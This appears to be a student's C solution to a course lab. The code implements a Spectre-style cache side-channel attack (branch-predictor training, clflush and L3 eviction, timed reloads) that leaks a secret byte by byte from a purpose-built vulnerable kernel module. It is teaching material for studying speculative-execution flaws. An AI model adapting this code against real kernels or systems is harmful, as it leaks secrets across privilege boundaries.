/*
 * Exploiting Speculative Execution
 *
 * Part 3
 */

#include <stdio.h>
#include <stdlib.h>
#include <unistd.h>

#include "labspectre.h"
#include "labspectreipc.h"

#define L2_L3_THRESHOLD 120     // (Threshold from Lab 2: 1.5.txt) + 2
#define SELECTED_SMALL_OFFSET 0
#define L3_SIZE 11534336
#define CACHE_LINE_SIZE 64
#define NUM_CACHE_LINES_L3 (L3_SIZE / CACHE_LINE_SIZE)

// Iterates through the frequency array to find which value has the highest count
int mode(int frequency[], int length) {
    int max_count = 0;
    int most_occurring_value = 0;

    for (int i = 0; i < length; i++) {
        if (frequency[i] > max_count) {
            max_count = frequency[i];
            most_occurring_value = i;
        }
    }

    return most_occurring_value;
}

void evict_cache() {
    // Allocates a buffer large enough to evict the L3 cache.
    // Empirically, we use 1.5x the number of cache lines to increase the likelihood of full eviction
    size_t num_eviction_lines_l3 = (size_t) (NUM_CACHE_LINES_L3 * 1.5);
    uint64_t *eviction_buffer = (uint64_t *) malloc(num_eviction_lines_l3 * CACHE_LINE_SIZE);
    if (!eviction_buffer) return;

    volatile uint64_t tmp;

    // Evicts the L3 cache using the eviction buffer
    // Also, writing to and reading from a cache line ensures it is brought to L1,
    // which is more effective than doing either operation alone
    for (int i = 0; i < num_eviction_lines_l3; i++) {
        // Advances by 8 elements per iteration, resulting in the advancement of exactly 64 bytes;
        // ensures a one full cache line sweep per iteration
        eviction_buffer[i * 8] ^= 1;    // Writes to the eviction buffer
        tmp = eviction_buffer[i * 8];   // Reads the eviction buffer
    }

    asm volatile("mfence"); // Ensures all memory operations are finished before the attack starts
    free(eviction_buffer);
}

/*
 * call_kernel_part3
 * Performs the COMMAND_PART3 call in the kernel
 *
 * Arguments:
 *  - kernel_fd: A file descriptor to the kernel module
 *  - shared_memory: Memory region to share with the kernel
 *  - offset: The offset into the secret to try and read
 */
static inline void call_kernel_part3(int kernel_fd, char *shared_memory, size_t offset) {
    spectre_lab_command local_cmd;
    local_cmd.kind = COMMAND_PART3;
    local_cmd.arg1 = (uint64_t)shared_memory;
    local_cmd.arg2 = offset;

    write(kernel_fd, (void *)&local_cmd, sizeof(local_cmd));
}

/*
 * run_attacker
 *
 * Arguments:
 *  - kernel_fd: A file descriptor referring to the lab vulnerable kernel module
 *  - shared_memory: A pointer to a region of memory shared with the kernel
 */
int run_attacker(int kernel_fd, char *shared_memory) {
    char leaked_str[SHD_SPECTRE_LAB_SECRET_MAX_LEN];
    size_t current_offset = 0;

    printf("Launching attacker\n");

    for (current_offset = 0; current_offset < SHD_SPECTRE_LAB_SECRET_MAX_LEN; current_offset++) {
        char leaked_byte;

        // [Part 3]- Fill this in!
        // leaked_byte = ??

        // Stores the frequency of each inferred value within a 100-sample window to reduce noise
        // by selecting the most frequent value
        int frequency[SHD_SPECTRE_LAB_SHARED_MEMORY_NUM_PAGES];
        memset(frequency, 0, sizeof(frequency));

        for (int i = 0; i < 100; i++) {
            // Trains the branch predictor to favor the if branch by calling the method with a small offset
            call_kernel_part3(kernel_fd, shared_memory, SELECTED_SMALL_OFFSET);

            // Evicts the entire 256-page memory region from cache using clflush
            for (int j = 0; j < SHD_SPECTRE_LAB_SHARED_MEMORY_NUM_PAGES; j++) {
                uintptr_t base_address = (uintptr_t) shared_memory;
                uintptr_t target_address = (uintptr_t) (base_address + SHD_SPECTRE_LAB_PAGE_SIZE * j);
                clflush((void *) target_address);
            }

            // Pressure-evicts L3 to force part3_limit to be uncached, increasing the speculative execution window
            evict_cache();

            // Invokes the victim function to leak a specific secret byte by setting the correct offset
            call_kernel_part3(kernel_fd, shared_memory, current_offset);

            // Reloads the memory region, timing each access and using the measured latency
            // to infer the value of the secret
            for (int j = 0; j < SHD_SPECTRE_LAB_SHARED_MEMORY_NUM_PAGES; j++) {
                uintptr_t base_address = (uintptr_t) shared_memory;
                uintptr_t target_address = (uintptr_t) (base_address + SHD_SPECTRE_LAB_PAGE_SIZE * j);
                uint64_t measured_time = time_access((void *) target_address);

                // If the access is below the threshold (i.e., "fast"), it was likely cached from speculative execution
                if (measured_time < L2_L3_THRESHOLD) {
                    frequency[j]++;
                }
            }
        }

        int best = mode(frequency, SHD_SPECTRE_LAB_SHARED_MEMORY_NUM_PAGES);
        leaked_byte = (char) best;

        if (leaked_byte == '\x00') {
            if (frequency[best] < 5) { // Implements a heuristic confidence check to prevent premature termination
                current_offset--;   // Retries the offset if the hit count is too low
                continue;
            }

            leaked_str[current_offset] = leaked_byte;
            break;
        }

        leaked_str[current_offset] = leaked_byte;
    }

    printf("\n\n[Part 3] We leaked:\n%s\n", leaked_str);

    close(kernel_fd);
    return EXIT_SUCCESS;
}
